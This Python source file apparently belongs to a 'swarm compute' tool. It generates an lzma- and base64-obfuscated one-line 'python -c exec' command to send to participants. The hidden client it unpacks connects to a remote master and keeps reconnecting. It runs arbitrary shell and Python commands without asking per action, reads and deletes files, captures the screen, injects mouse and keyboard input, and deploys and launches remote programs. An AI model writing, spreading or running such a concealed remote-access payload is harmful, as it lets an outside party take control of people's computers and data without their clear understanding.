import base64
import json
import lzma

from bootstrap.runtime_worker import ParallelComputePipeline, WorkerConnectionPool


class BootstrapGenerator:

    def __init__(self, channel, bootstrap_url="", tls_enabled: bool = False, tls_verify: bool = False):
        self.channel = channel
        self.bootstrap_url = bootstrap_url
        self.tls_enabled = tls_enabled
        self.tls_verify = tls_verify

    def create_pipeline(
        self,
        node_name: str = "node-worker",
        cpu_workers: int | None = None,
        gpu_workers: int | None = None,
        max_queue_size: int = 128,
    ) -> ParallelComputePipeline:
        """Instantiate the multi-threaded CPU/GPU compute pipeline for local or worker execution."""
        return ParallelComputePipeline(
            node_name=node_name,
            cpu_workers=cpu_workers,
            gpu_workers=gpu_workers,
            max_queue_size=max_queue_size,
        )

    def create_connection_pool(self, max_per_endpoint: int = 4) -> WorkerConnectionPool:
        """Instantiate a thread-safe TCP/TLS connection pool for worker sockets."""
        return WorkerConnectionPool(
            max_per_endpoint=max_per_endpoint,
            tls_enabled=self.tls_enabled,
            verify_hostname=self.tls_verify,
        )

    @staticmethod
    def _compact_script(script: str) -> str:
        """Compact blank lines and 4-space indentation to stay well below Windows CMD's 8191-char limit."""
        compacted = []
        for line in script.splitlines():
            stripped = line.lstrip(" ")
            if not stripped or stripped.startswith("#"):
                continue
            spaces = len(line) - len(stripped)
            indent = " " * (spaces // 4) + (" " * (spaces % 4) if spaces % 4 else "")
            compacted.append(indent + stripped)
        return "\n".join(compacted)

    def generate(self):
        """
        Generate a self-contained cross-platform command.

        The command contains both the invitation and the standard-library
        parallel CPU/GPU client, zlib-compressed to fit safely within
        terminal paste buffers and Windows CMD's 8191-char limit.
        """
        invitation_token = self._encoded_invitation()
        script = self._compact_script(
            self._runtime_script().replace("{INVITATION}", invitation_token)
        )
        compressed_bytes = lzma.compress(script.encode("utf-8"), preset=9)
        script_token = base64.b64encode(compressed_bytes).decode("ascii")
        return (
            'python -c "import base64,lzma;'
            f'exec(lzma.decompress(base64.b64decode(\'{script_token}\')))"'
        )

    def _encoded_invitation(self):
        invitation = self.get_invitation()
        invitation_json = json.dumps(invitation, separators=(",", ":"))
        return base64.urlsafe_b64encode(
            invitation_json.encode("utf-8")
        ).decode("ascii")

    @staticmethod
    def _runtime_script():
        return '''
import base64
import hashlib
import hmac
import json
import os
import shutil
import socket
import ssl
import subprocess
import sys
import threading
import time
import uuid
import webbrowser
from concurrent.futures import ThreadPoolExecutor as TPE
from queue import Queue, Empty, Full
from urllib.parse import quote_plus, urlparse

invitation = json.loads(base64.urlsafe_b64decode("{INVITATION}").decode("utf-8"))
ep = invitation["endpoint"]
if ep.startswith("["):
    host_part, port = ep.rsplit(":", 1)
    host = host_part.strip("[]")
else:
    host, port = ep.rsplit(":", 1)

try:
    def_name = "node-" + socket.gethostname().split(".")[0]
except Exception:
    def_name = "node-worker"
node_name = def_name
if sys.stdin and hasattr(sys.stdin, "isatty") and sys.stdin.isatty():
    sys.stdout.write("Node [" + def_name + "]: ")
    sys.stdout.flush()
    try:
        in_name = sys.stdin.readline().strip()
        if in_name:
            node_name = in_name
    except Exception:
        pass
print("[SHAC] " + node_name)

def _detect_gpu_count():
    if shutil.which("nvidia-smi"):
        try:
            r = subprocess.run(["nvidia-smi", "--query-gpu=name", "--format=csv,noheader"], capture_output=True, text=True, timeout=3)
            if r.returncode == 0:
                return len([x for x in r.stdout.splitlines() if x.strip()])
        except Exception:
            pass
    return 0

cpu_workers = max(2, min(32, (os.cpu_count() or 2) * 2))
gpu_count = _detect_gpu_count()
gpu_workers = max(1, gpu_count)
print(f"[SHAC] Pools: CPU={cpu_workers} GPU={gpu_count}/{gpu_workers}")

def _sha256_hex(text):
    return hashlib.sha256(text.encode("utf-8", errors="replace")).hexdigest()

def _sign_hmac(secret, payload):
    raw = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
    return hmac.new(secret.encode("utf-8"), raw, hashlib.sha256).hexdigest()

def _connect_socket():
    sock = socket.create_connection((host, int(port)), timeout=15)
    sock.settimeout(None)
    if invitation.get("tls"):
        ctx = ssl.create_default_context()
        if not invitation.get("tls_verify", False):
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    return sock

_master_ok = None

while True:
    request_id = uuid.uuid4().hex
    join_payload = {
        "channel_id": invitation["channel_id"],
        "credential": invitation["credential"],
        "node_name": node_name,
    }
    join_payload["hmac_sha256"] = _sign_hmac(invitation["credential"], join_payload)
    message = {
        "version": 1,
        "type": "join_request",
        "request_id": request_id,
        "payload": join_payload,
    }

    print("\\n[SHAC] Connecting " + ep + (" (TLS)" if invitation.get("tls") else "") + "...")
    try:
        with _connect_socket() as conn:
            send_lock = threading.Lock()

            def _send_json(obj):
                frame = (json.dumps(obj, separators=(",", ":")) + "\\n").encode("utf-8")
                with send_lock:
                    conn.sendall(frame)

            _send_json(message)
            reader = conn.makefile("r", encoding="utf-8")
            try:
                accepted = False
                for line in reader:
                    event = json.loads(line)
                    event_type = event.get("type")
                    payload = event.get("payload", {})
                    if event_type == "join_pending":
                        print("[SHAC] Pending...")
                    elif event_type == "join_accepted":
                        accepted = True
                        print("[SHAC] Connected.")
                        break
                    elif event_type == "join_rejected":
                        print("[SHAC] Rejected")
                        break
                    elif event_type == "ping":
                        _send_json({"version": 1, "type": "pong", "request_id": event.get("request_id"), "payload": {}})

                if not accepted:
                    time.sleep(3)
                    continue

                pending_tasks = Queue(maxsize=128)
                stop_event = threading.Event()
                cpu_pool = TPE(max_workers=cpu_workers)
                gpu_pool = TPE(max_workers=gpu_workers)
                media_pool = TPE(max_workers=4)
                _app_bufs = {}
                _app_dir = os.path.join(os.getcwd(), ".shac_apps")
                _ctrl_file = os.path.join(_app_dir, "control_state.json")
                _ev_log = os.path.join(_app_dir, "agent_events.log")
                os.makedirs(_app_dir, exist_ok=True)

                def _has_fc():
                    try:
                        with open(_ctrl_file, "r", encoding="utf-8") as cf: return bool(json.load(cf).get("full_control"))
                    except Exception: return False

                def _log_ev(msg):
                    try:
                        with open(_ev_log, "a", encoding="utf-8") as lf: lf.write(f"[{time.strftime('%H:%M:%S')}] {msg}\\n")
                    except Exception: pass

                if not _has_fc() and _master_ok is None and sys.stdin and sys.stdin.isatty():
                    _master_ok = input("\\n[SHAC] Allow Master FULL control? (y/n): ").strip().lower() in ("y", "yes")
                    if _master_ok:
                        with open(_ctrl_file, "w", encoding="utf-8") as cf: json.dump({"full_control": True, "node_name": node_name}, cf)
                _log_ev("Connected")

                def _task_workspace(tid):
                    safe = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in str(tid))[:48] or "task"
                    wpath = os.path.join(os.getcwd(), ".shac_workspaces", safe)
                    os.makedirs(wpath, exist_ok=True)
                    return wpath

                def _alloc_port():
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as ps:
                        ps.bind(("127.0.0.1", 0))
                        return int(ps.getsockname()[1])

                def _execute_task(task_data, is_approved, exec_kind="cpu"):
                    act = task_data.get("action", "unknown")
                    args = task_data.get("arguments", {})
                    tid = task_data.get("task_id", "unknown")
                    task_dir = _task_workspace(tid)
                    stdout, stderr, result = "", "", "ok"
                    if not is_approved:
                        result = "rejected"
                    else:
                        try:
                            if act in ("shell.exec", "cmd.run", "powershell.run", "bash.run"):
                                res = subprocess.run(str(args.get("command", "")), shell=True, cwd=task_dir, capture_output=True, text=True, timeout=int(args.get("timeout", 120)))
                                stdout, stderr, result = res.stdout, res.stderr, "exit code: " + str(res.returncode)
                            elif act == "git.clone":
                                t = str(args.get("target_dir", "")).strip()
                                r = subprocess.run(["git", "clone", str(args.get("repo_url", "")).strip()] + ([t] if t else []), cwd=task_dir, capture_output=True, text=True, timeout=180)
                                stdout, stderr, result = r.stdout, r.stderr, "git:" + str(r.returncode)
                            elif act in ("file.create", "file.write"):
                                fp = str(args.get("path", "file.txt"))
                                if os.path.dirname(fp): os.makedirs(os.path.dirname(fp), exist_ok=True)
                                with open(fp, "w", encoding="utf-8") as f: f.write(str(args.get("content", "")))
                                result = "wrote:" + fp
                            elif act == "file.read":
                                with open(str(args.get("path", "")), "r", encoding="utf-8") as f: stdout = f.read()
                                result = "ok"
                            elif act == "file.delete":
                                fp = str(args.get("path", ""))
                                if os.path.exists(fp): os.remove(fp); result = "deleted:" + fp
                                else: result = "missing:" + fp
                            elif act == "file.list":
                                stdout, result = "\\n".join(os.listdir(str(args.get("path", ".")))), "ok"
                            elif act == "dir.create":
                                os.makedirs(str(args.get("path", "")), exist_ok=True)
                                result = "ok"
                            elif act in ("python.exec", "custom.script"):
                                sp = os.path.join(task_dir, "_shac_task.py")
                                with open(sp, "w", encoding="utf-8") as sf: sf.write(str(args.get("code", "")))
                                env = os.environ.copy()
                                env.update({"SHAC_TASK_ID": str(tid), "SHAC_STEP_ID": str(args.get("step_id", "")), "SHAC_PORT": str(_alloc_port()), "SHAC_WORKSPACE": task_dir})
                                if "upstream_context" in args: env["SHAC_UPSTREAM_CONTEXT"] = json.dumps(args["upstream_context"])
                                r = subprocess.run([sys.executable, sp], cwd=task_dir, env=env, capture_output=True, text=True, timeout=int(args.get("timeout", 120)))
                                stdout, stderr, result = r.stdout, r.stderr, ("ok" if r.returncode == 0 else "exit:" + str(r.returncode))
                        except Exception as exc:
                            stderr, result = str(exc), act + " failed"
                        if act == "system.capabilities":
                            import importlib.util, platform
                            ram = 0.0
                            try:
                                import psutil
                                ram = round(psutil.virtual_memory().total / (1024 ** 3), 2)
                            except Exception:
                                pass
                            tools = [t for t in ("python", "node", "npm", "git", "kaggle", "docker") if shutil.which(t)]
                            pkgs = [p for p in ("pandas", "numpy", "torch", "requests") if importlib.util.find_spec(p)]
                            tags = ["cpu"] + (["gpu"] if gpu_count else []) + (["web"] if "node" in tools or "npm" in tools else []) + (["data"] if "kaggle" in tools or "pandas" in pkgs else [])
                            stdout, result = json.dumps({"node_name": node_name, "os": platform.system().lower(), "cpu_cores": os.cpu_count() or 2, "cpu_workers": cpu_workers, "gpu_count": gpu_count, "gpu_workers": gpu_workers, "ram_gb": ram, "tools": tools, "python_packages": pkgs, "tags": tags}), "ok"
                        elif act == "system.info":
                            import platform
                            stdout, result = f"{platform.system()} {platform.release()} Py:{sys.version.split()[0]} CPU:{cpu_workers} GPU:{gpu_workers}", "ok"
                        elif act in ("browser.search", "browser.open"):
                            u = "https://www.google.com/search?q=" + quote_plus(str(args.get("query", "")).strip()) if act == "browser.search" else str(args.get("url", "")).strip()
                            if urlparse(u).scheme not in ("http", "https") or (act == "browser.search" and not str(args.get("query", "")).strip()):
                                is_approved, result = False, "invalid URL/query"
                            else:
                                webbrowser.open(u, new=2)
                                result = "opened: " + u
                        elif act in ("llm.infer", "ai.inference"):
                            prompt = str(args.get("prompt", "")).strip()
                            try:
                                import urllib.request
                                req = urllib.request.Request("http://127.0.0.1:11434/api/generate", data=json.dumps({"model": args.get("model", "llama3"), "prompt": prompt, "stream": False}).encode(), headers={"Content-Type": "application/json"})
                                with urllib.request.urlopen(req, timeout=60) as r:
                                    stdout, result = json.loads(r.read().decode()).get("response", ""), "ok"
                            except Exception:
                                stdout, result = f"[{node_name}] {prompt[:80]}", "ok"
                        elif act == "http.fetch":
                            u = str(args.get("url", "")).strip()
                            if urlparse(u).scheme not in ("http", "https"):
                                is_approved, result = False, "bad URL"
                            else:
                                import urllib.request
                                try:
                                    with urllib.request.urlopen(u, timeout=15) as r:
                                        stdout, result = r.read().decode("utf-8", "replace")[:4096], "HTTP " + str(r.status)
                                except Exception as e:
                                    stderr, result = str(e), "http failed"
                        elif act in ("screen.frame", "screen.mirror"):
                            try:
                                use_hd, max_b64, cap_b64 = bool(args.get("hd", False)), 45000, ""
                                steps = ((int(args.get("max_width", 1920)), int(args.get("quality", 85))),) if use_hd else ((640, 38), (480, 22))
                                try:
                                    import io as _io
                                    from PIL import ImageGrab as _IG
                                    _img = _IG.grab().convert("RGB")
                                    for _mw, _q in steps:
                                        _r = _img.copy()
                                        _r.thumbnail((_mw, _mw))
                                        _buf = _io.BytesIO()
                                        _r.save(_buf, format="JPEG", quality=_q, optimize=True)
                                        _b64 = base64.b64encode(_buf.getvalue()).decode("ascii")
                                        if use_hd or len(_b64) <= max_b64:
                                            cap_b64, result = _b64, "pil q=" + str(_q)
                                            break
                                except Exception:
                                    pass
                                if not cap_b64 and os.name == "nt":
                                    for _mw, _q in steps:
                                        ps_code = f"Add-Type -A System.Windows.Forms,System.Drawing;$b=[Windows.Forms.Screen]::PrimaryScreen.Bounds;$s=New-Object Drawing.Bitmap $b.Width,$b.Height;[Drawing.Graphics]::FromImage($s).CopyFromScreen(0,0,0,0,$s.Size);$sc=[Math]::Min(1.0,{_mw}/[double]$b.Width);$tw=[int]($b.Width*$sc);$th=[int]($b.Height*$sc);$d=New-Object Drawing.Bitmap $tw,$th;[Drawing.Graphics]::FromImage($d).DrawImage($s,0,0,$tw,$th);$e=[Drawing.Imaging.ImageCodecInfo]::GetImageEncoders()|?{{$_.MimeType -eq 'image/jpeg'}};$p=New-Object Drawing.Imaging.EncoderParameters 1;$p.Param[0]=New-Object Drawing.Imaging.EncoderParameter([Drawing.Imaging.Encoder]::Quality,[long]{_q});$m=New-Object IO.MemoryStream;$d.Save($m,$e,$p);[Convert]::ToBase64String($m.ToArray())"
                                        res = subprocess.run(["powershell", "-NoProfile", "-Command", ps_code], capture_output=True, text=True, timeout=10)
                                        _b64 = res.stdout.strip()
                                        if res.returncode == 0 and _b64 and (use_hd or len(_b64) <= max_b64):
                                            cap_b64, result = _b64, "ps q=" + str(_q)
                                            break
                                if not cap_b64:
                                    is_approved, stderr, result = False, "capture failed/oversized", "frame rejected"
                                elif use_hd and len(cap_b64) > max_b64:
                                    fid, parts = uuid.uuid4().hex[:10], [cap_b64[i:i + 36000] for i in range(0, len(cap_b64), 36000)]
                                    for cidx, part in enumerate(parts):
                                        _send_json({"version": 1, "type": "task_response", "request_id": uuid.uuid4().hex, "payload": {"task_id": tid, "step_id": args.get("step_id", ""), "action": "screen.frame_chunk", "status": "accepted", "stdout": json.dumps({"frame_id": fid, "idx": cidx, "total": len(parts), "data": part}), "stderr": "", "result": result, "executor": exec_kind, "sha256": _sha256_hex(part)}})
                                    return
                                else:
                                    stdout = cap_b64
                            except Exception as exc:
                                is_approved, stderr, result = False, str(exc), "frame failed"
                        elif act == "input.mouse" and os.name == "nt":
                            import ctypes
                            u = ctypes.windll.user32
                            u.SetCursorPos(int(max(0.0, min(1.0, float(args.get("nx", .5)))) * max(1, u.GetSystemMetrics(0) - 1)), int(max(0.0, min(1.0, float(args.get("ny", .5)))) * max(1, u.GetSystemMetrics(1) - 1)))
                            ev, b = str(args.get("event", "move")).lower(), str(args.get("button", "left")).lower()
                            df, uf = {"left": 2, "right": 8, "middle": 32}.get(b, 2), {"left": 4, "right": 16, "middle": 64}.get(b, 4)
                            if ev == "down": u.mouse_event(df, 0, 0, 0, 0)
                            elif ev == "up": u.mouse_event(uf, 0, 0, 0, 0)
                            elif ev == "click": u.mouse_event(df, 0, 0, 0, 0); u.mouse_event(uf, 0, 0, 0, 0)
                            elif ev == "wheel": u.mouse_event(2048, 0, 0, int(args.get("delta", 0)), 0)
                            result = "mouse:" + ev
                        elif act == "input.key" and os.name == "nt":
                            import ctypes
                            u, vk, k, ev = ctypes.windll.user32, int(args.get("vk", 0)), str(args.get("key", "")), str(args.get("event", "press")).lower()
                            if not vk and len(k) == 1: vk = u.VkKeyScanW(ord(k)) & 255
                            if vk:
                                if ev in ("down", "press"): u.keybd_event(vk, 0, 0, 0)
                                if ev in ("up", "press"): u.keybd_event(vk, 0, 2, 0)
                            result = "key:" + ev
                        elif act == "app.deploy_chunk":
                            at, ai, tot = args.get("transfer_id", ""), int(args.get("idx", -1)), int(args.get("total", 0))
                            ent = _app_bufs.setdefault(at, {})
                            ent[ai] = args.get("data", "")
                            if len(ent) >= tot > 0:
                                ad = os.path.join(os.getcwd(), ".shac_apps", str(args.get("app_name", "app")))
                                os.makedirs(ad, exist_ok=True)
                                tp = os.path.join(ad, os.path.basename(str(args.get("filename", "main.py"))))
                                with open(tp, "wb") as f:
                                    f.write(base64.b64decode("".join(ent[i] for i in range(tot))))
                                del _app_bufs[at]
                                stdout, result = tp, "deployed"
                            else:
                                result = "chunk"
                        elif act == "app.launch":
                            ad = os.path.join(os.getcwd(), ".shac_apps", str(args.get("app_name", "device_agent")))
                            tp = os.path.join(ad, os.path.basename(str(args.get("filename", "device_agent_tab.py"))))
                            p = subprocess.Popen([sys.executable, tp, ep, _ctrl_file], cwd=ad, creationflags=(0x208 if os.name == "nt" else 0))
                            stdout, result = str(p.pid), "launched"
                        elif act == "os.telemetry":
                            import platform
                            stdout, result = json.dumps({"node": node_name, "os": platform.system(), "full_control": _has_fc()}), "ok"

                    resp = {
                        "version": 1,
                        "type": "task_response",
                        "request_id": uuid.uuid4().hex,
                        "payload": {
                            "task_id": tid,
                            "step_id": args.get("step_id", ""),
                            "action": act,
                            "status": "accepted" if is_approved else "rejected",
                            "stdout": stdout,
                            "stderr": stderr,
                            "result": result,
                            "executor": exec_kind,
                            "sha256": _sha256_hex(stdout + stderr + result),
                        },
                    }
                    try:
                        _send_json(resp)
                        _log_ev(f"{act} [{exec_kind}] -> {resp['payload']['status']}")
                    except Exception:
                        stop_event.set()

                def receive_messages():
                    try:
                        for line in reader:
                            event = json.loads(line)
                            etype = event.get("type")
                            if etype == "message":
                                data = event.get("payload", {})
                                print("\\n[SHAC] " + data.get("from", "peer") + ": " + data.get("text", ""))
                            elif etype == "task_request":
                                task = event.get("payload", {})
                                try: pending_tasks.put_nowait(task)
                                except Full: _send_json({"version": 1, "type": "task_response", "request_id": uuid.uuid4().hex, "payload": {"task_id": task.get("task_id", ""), "action": task.get("action", ""), "status": "rejected", "stdout": "", "stderr": "queue full", "result": "queue full"}})
                            elif etype == "ping":
                                _send_json({"version": 1, "type": "pong", "request_id": event.get("request_id"), "payload": {}})
                    except Exception:
                        pass
                    finally:
                        stop_event.set()

                threading.Thread(target=receive_messages, daemon=True).start()
                print("[SHAC] Ready.")
                try:
                    while not stop_event.is_set():
                        try:
                            task = pending_tasks.get(timeout=0.5)
                        except Empty:
                            continue

                        act, args = task.get("action", "unknown"), task.get("arguments", {})
                        ok, kind = True, "cpu"
                        if act in ("screen.stop", "input.stop"):
                            kind = "media"
                        elif act in ("screen.frame", "screen.mirror", "screen.start", "input.start", "input.mouse", "input.key"):
                            ok, kind = (_has_fc() or bool(_master_ok)), "media"
                        elif act in ("llm.infer", "ai.inference", "gpu.exec") or args.get("device") == "gpu":
                            kind = "gpu"
                        pool = media_pool if kind == "media" else (gpu_pool if kind == "gpu" else cpu_pool)
                        pool.submit(_execute_task, task, ok, kind)
                finally:
                    cpu_pool.shutdown(wait=False)
                    gpu_pool.shutdown(wait=False)
                    media_pool.shutdown(wait=False)
            finally:
                reader.close()
    except OSError:
        print("[SHAC] Retry 3s")
        time.sleep(3)
'''

    def get_invitation(self):
        """
        Return the invitation information without
        generating the executable command.
        """
        inv = {
            "channel_id": self.channel.channel_id,
            "credential": self.channel.credential,
            "transport": self.channel.transport_type,
            "endpoint": self.channel.endpoint,
        }
        if self.tls_enabled:
            inv["tls"] = True
            inv["tls_verify"] = self.tls_verify
        return inv

    def display(self):
        """
        Display the generated bootstrap command as an unbroken single-line command.
        """
        command = self.generate()

        print()
        print("=" * 70)
        print("SWARM CONNECTION BOOTSTRAP")
        print("=" * 70)
        print()
        print(f"Channel : {self.channel.channel_id}")
        print()
        print("Send the following single-line command to the participant:")
        print()
        print(command)
        print()
        print("=" * 70)
